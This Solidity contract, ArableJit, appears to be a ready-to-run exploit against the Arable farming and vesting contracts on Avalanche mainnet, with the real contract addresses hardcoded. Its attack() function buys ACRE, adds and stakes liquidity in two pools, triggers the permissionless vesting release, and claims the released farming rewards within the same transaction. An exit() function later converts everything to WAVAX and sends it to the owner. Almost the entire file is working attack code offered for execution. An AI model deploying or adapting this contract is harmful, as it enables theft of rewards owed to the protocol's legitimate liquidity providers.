// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

interface IERC20J {
    function balanceOf(address) external view returns (uint256);
    function transfer(address,uint256) external returns (bool);
    function approve(address,uint256) external returns (bool);
    function transferFrom(address,address,uint256) external returns (bool);
}
interface IWAVAXJ is IERC20J { function deposit() external payable; function withdraw(uint256) external; }
interface IPairJ is IERC20J {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112,uint112,uint32);
    function swap(uint256,uint256,address,bytes calldata) external;
    function mint(address) external returns (uint256);
    function burn(address) external returns (uint256,uint256);
}
interface IVestingJ {
    function release() external;
    function totalAmount() external view returns (uint256);
    function startAmount() external view returns (uint256);
    function startTime() external view returns (uint256);
    function totalReleased() external view returns (uint256);
    function divider() external view returns (uint256);
    function numerator() external view returns (uint256);
}
interface IRootJ { function releaseToMember(address) external; }
interface IFarmingJ {
    function deposit(uint256,uint256,bool) external;
    function claim(uint256) external;
    function requestWithdraw(uint256,uint256,bool) external;
    function getTotalDistributableRewards() external view returns (uint256);
    function poolInfo(uint256) external view returns (address,uint256,uint256,uint256);
    function paused() external view returns (bool);
}
interface ILockerJ { function lockSize() external view returns (uint256); function releaseLock(uint256) external; }

/// @title ArableJit — EX-249 combined pool0 + pool2 JIT reward capture (GO maturity_gated)
/// @notice Permissionless ArableVesting.release() + RootDistributor.releaseToMember(Farming) +
///         Farming instantaneous LP reward accounting. The helper buys ACRE, supplies both
///         pool0 (WAVAX-ACRE, alloc 165) and pool2 (USDT.e-ACRE, alloc 180) liquidity, stakes,
///         triggers release and claims both, sells ACRE, and locks LP for 14 days. Exit after
///         unlock burns both LPs, sells ACRE, swaps USDT.e back to WAVAX and sends all WAVAX
///         to owner. Not audited for production use beyond this execution package.
contract ArableJit {
    address public constant ACRE    = 0x00EE200Df31b869a321B10400Da10b561F3ee60d;
    address public constant WAVAX   = 0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7;
    address public constant PAIR0   = 0x64694FC8dFCA286bF1A15b0903FAC98217dC3AD7;
    address public constant PAIR2   = 0xB448A6772648DA6d16Ab0167484242e07AbF644E;
    address public constant TJ_WAVAX_USDT = 0xeD8CBD9F0cE3C6986b22002F03c6475CEb7a6256;
    address public constant USDTE   = 0xc7198437980c041c805A1EDcbA50c1Ce5db95118;
    address public constant VESTING = 0xad1cDD8Fd63d21B39967222c9169735A7f5656CB;
    address public constant ROOT    = 0x842C14962E09FeA54eC9E320a8beE90aD8B32316;
    address public constant FARMING = 0x598EBAC38cF211749b1277c9a34d217226A476Af;
    address public constant LOCKER  = 0x078310e7d6ada2A2dd7EEBee4fB04F4D199a65Fe;
    uint256 public constant ONE_YEAR = 365 days;
    uint256 public constant LOCK_SECONDS = 1209600; // 14 days

    address public immutable owner;
    uint256 public lockId0;
    uint256 public lockId2;
    uint256 public lp0;
    uint256 public lp2;
    uint256 public unlockTime;
    bool public attacked;
    bool public exited;

    event Attack(uint256 wavaxIn, uint256 buyX, uint256 swapU, uint256 lp0, uint256 lp2, uint256 rewardAcre, uint256 wavaxRewardSale, uint256 lockId0, uint256 lockId2, uint256 unlockTime);
    event Exit(uint256 wavaxReturned);

    constructor() { owner = msg.sender; }
    receive() external payable {}

    function _out(uint256 ain, uint256 rin, uint256 rout) internal pure returns (uint256) {
        if (ain == 0) return 0;
        uint256 a = ain * 997;
        return (a * rout) / (rin * 1000 + a);
    }

    function releasableNow() public view returns (uint256) {
        uint256 startTime = IVestingJ(VESTING).startTime();
        if (block.timestamp <= startTime) return 0;
        uint256 totalAmount = IVestingJ(VESTING).totalAmount();
        uint256 startAmount = IVestingJ(VESTING).startAmount();
        uint256 totalReleased = IVestingJ(VESTING).totalReleased();
        uint256 divider = IVestingJ(VESTING).divider();
        uint256 numerator = IVestingJ(VESTING).numerator();
        uint256 yearIndex = (block.timestamp - startTime) / ONE_YEAR;
        uint256 yearAmount = startAmount;
        uint256 pastYearsAmount;
        for (uint256 i = 0; i < yearIndex; i++) {
            pastYearsAmount += yearAmount;
            yearAmount = yearAmount * numerator / divider;
        }
        if (pastYearsAmount + yearAmount > totalAmount) yearAmount = totalAmount - pastYearsAmount;
        uint256 currentYearAmount = yearAmount * (block.timestamp - yearIndex * ONE_YEAR - startTime) / ONE_YEAR;
        return pastYearsAmount + currentYearAmount - totalReleased;
    }

    /// @param wavaxAmount WAVAX pulled from owner (must approve helper first)
    /// @param buyX WAVAX spent to buy ACRE on pool0
    /// @param swapU WAVAX swapped to USDT.e for pool2 (must be <= wavaxAmount - buyX)
    /// @param minRelease abort if vesting backlog below this ACRE wei
    /// @param minReward abort if claimed Farming rewards below this ACRE wei
    function attack(uint256 wavaxAmount, uint256 buyX, uint256 swapU, uint256 minRelease, uint256 minReward) external {
        require(msg.sender == owner, "owner");
        require(!attacked, "already attacked");
        require(block.chainid == 43114, "chain");
        require(wavaxAmount > 0 && buyX > 0 && swapU > 0 && buyX + swapU <= wavaxAmount, "params");
        require(!IFarmingJ(FARMING).paused(), "farming paused");
        require(releasableNow() >= minRelease, "backlog consumed");
        require(IFarmingJ(FARMING).getTotalDistributableRewards() == 0, "farming pending nonzero");
        (, , , uint256 lockA) = IFarmingJ(FARMING).poolInfo(0);
        (, , , uint256 lockB) = IFarmingJ(FARMING).poolInfo(2);
        require(lockA == LOCK_SECONDS && lockB == LOCK_SECONDS, "lock changed");

        require(IERC20J(WAVAX).transferFrom(msg.sender, address(this), wavaxAmount), "wavax pull");

        // 1) buy ACRE on pool0 with buyX
        IPairJ pair0 = IPairJ(PAIR0);
        (uint112 r0, uint112 r1, ) = pair0.getReserves();
        uint256 acreOut = _out(buyX, uint256(r1), uint256(r0));
        IERC20J(WAVAX).transfer(PAIR0, buyX);
        pair0.swap(acreOut, 0, address(this), "");

        // 2) swap swapU WAVAX -> USDT.e on deep TraderJoe pair
        IPairJ tj = IPairJ(TJ_WAVAX_USDT);
        (uint112 t0, uint112 t1, ) = tj.getReserves();
        require(IERC20J(WAVAX).transfer(TJ_WAVAX_USDT, swapU), "wavax tj");
        uint256 usdtOut = _out(swapU, uint256(t0), uint256(t1));
        tj.swap(0, usdtOut, address(this), "");

        // 3) add pool2 liquidity matched to pool2 ratio
        IPairJ pair2 = IPairJ(PAIR2);
        (uint112 s0, uint112 s1, ) = pair2.getReserves();
        uint256 dA2 = (usdtOut * uint256(s0)) / uint256(s1);
        require(IERC20J(ACRE).balanceOf(address(this)) >= dA2, "acre pool2");
        IERC20J(ACRE).transfer(PAIR2, dA2);
        IERC20J(USDTE).transfer(PAIR2, usdtOut);
        uint256 lp2Before = IERC20J(PAIR2).balanceOf(address(this));
        pair2.mint(address(this));
        lp2 = IERC20J(PAIR2).balanceOf(address(this)) - lp2Before;
        require(lp2 > 0, "no lp2");

        // 4) add pool0 liquidity with remaining WAVAX and ACRE (ratio-limited)
        (r0, r1, ) = pair0.getReserves();
        uint256 acreRem = IERC20J(ACRE).balanceOf(address(this));
        uint256 wRem = IERC20J(WAVAX).balanceOf(address(this));
        uint256 needW = (acreRem * uint256(r1)) / uint256(r0);
        uint256 dA0 = acreRem;
        uint256 dB0 = needW;
        if (needW > wRem) {
            dB0 = wRem;
            dA0 = (wRem * uint256(r0)) / uint256(r1);
        }
        require(dA0 > 0 && dB0 > 0, "no pool0 liq");
        IERC20J(ACRE).transfer(PAIR0, dA0);
        IERC20J(WAVAX).transfer(PAIR0, dB0);
        uint256 lp0Before = IERC20J(PAIR0).balanceOf(address(this));
        pair0.mint(address(this));
        lp0 = IERC20J(PAIR0).balanceOf(address(this)) - lp0Before;
        require(lp0 > 0, "no lp0");

        // 5) stake both LPs
        IERC20J(PAIR0).approve(FARMING, lp0);
        IFarmingJ(FARMING).deposit(0, lp0, false);
        IERC20J(PAIR2).approve(FARMING, lp2);
        IFarmingJ(FARMING).deposit(2, lp2, false);

        // 6) permissionless release pipeline
        IVestingJ(VESTING).release();
        IRootJ(ROOT).releaseToMember(FARMING);

        // 7) claim both pools and enforce minReward
        uint256 acBefore = IERC20J(ACRE).balanceOf(address(this));
        IFarmingJ(FARMING).claim(0);
        IFarmingJ(FARMING).claim(2);
        uint256 reward = IERC20J(ACRE).balanceOf(address(this)) - acBefore;
        require(reward >= minReward, "reward below min");

        // 8) sell all ACRE into pool0
        uint256 sellAmt = IERC20J(ACRE).balanceOf(address(this));
        (r0, r1, ) = pair0.getReserves();
        uint256 wOut = _out(sellAmt, uint256(r0), uint256(r1));
        IERC20J(ACRE).transfer(PAIR0, sellAmt);
        pair0.swap(0, wOut, address(this), "");

        // 9) request withdrawal -> 14-day TokenLocker locks
        uint256 id0 = ILockerJ(LOCKER).lockSize();
        IFarmingJ(FARMING).requestWithdraw(0, lp0, false);
        require(ILockerJ(LOCKER).lockSize() == id0 + 1, "lock0");
        lockId0 = id0;
        uint256 id2 = ILockerJ(LOCKER).lockSize();
        IFarmingJ(FARMING).requestWithdraw(2, lp2, false);
        require(ILockerJ(LOCKER).lockSize() == id2 + 1, "lock2");
        lockId2 = id2;
        unlockTime = block.timestamp + LOCK_SECONDS;
        attacked = true;
        emit Attack(wavaxAmount, buyX, swapU, lp0, lp2, reward, wOut, lockId0, lockId2, unlockTime);
    }

    /// @notice Callable by owner after the 14-day lock. Burns LP0/LP2, sells ACRE, converts USDT.e to WAVAX, sends all WAVAX to owner.
    function exit() external {
        require(msg.sender == owner, "owner");
        require(attacked && !exited, "no position");
        require(block.timestamp >= unlockTime, "locked");
        exited = true;
        ILockerJ(LOCKER).releaseLock(lockId0);
        ILockerJ(LOCKER).releaseLock(lockId2);
        IPairJ pair0 = IPairJ(PAIR0);
        uint256 lp0Bal = IERC20J(PAIR0).balanceOf(address(this));
        if (lp0Bal > 0) {
            IERC20J(PAIR0).transfer(PAIR0, lp0Bal);
            pair0.burn(address(this));
        }
        IPairJ pair2 = IPairJ(PAIR2);
        uint256 lp2Bal = IERC20J(PAIR2).balanceOf(address(this));
        if (lp2Bal > 0) {
            IERC20J(PAIR2).transfer(PAIR2, lp2Bal);
            pair2.burn(address(this));
        }
        uint256 acreBal = IERC20J(ACRE).balanceOf(address(this));
        if (acreBal > 0) {
            (uint112 r0, uint112 r1, ) = pair0.getReserves();
            uint256 wOut = _out(acreBal, uint256(r0), uint256(r1));
            IERC20J(ACRE).transfer(PAIR0, acreBal);
            pair0.swap(0, wOut, address(this), "");
        }
        uint256 usdtBal = IERC20J(USDTE).balanceOf(address(this));
        if (usdtBal > 0) {
            IPairJ tj = IPairJ(TJ_WAVAX_USDT);
            (uint112 t0, uint112 t1, ) = tj.getReserves();
            uint256 wOutU = _out(usdtBal, uint256(t1), uint256(t0));
            IERC20J(USDTE).transfer(TJ_WAVAX_USDT, usdtBal);
            tj.swap(wOutU, 0, address(this), "");
        }
        uint256 wBal = IERC20J(WAVAX).balanceOf(address(this));
        if (wBal > 0) {
            require(IERC20J(WAVAX).transfer(owner, wBal), "wavax send");
        }
        emit Exit(wBal);
    }

    function recoverToken(address token) external {
        require(msg.sender == owner, "owner");
        require(exited, "exit first");
        require(token != WAVAX && token != ACRE && token != USDTE, "core token");
        uint256 b = IERC20J(token).balanceOf(address(this));
        if (b > 0) require(IERC20J(token).transfer(owner, b), "recover");
    }
}
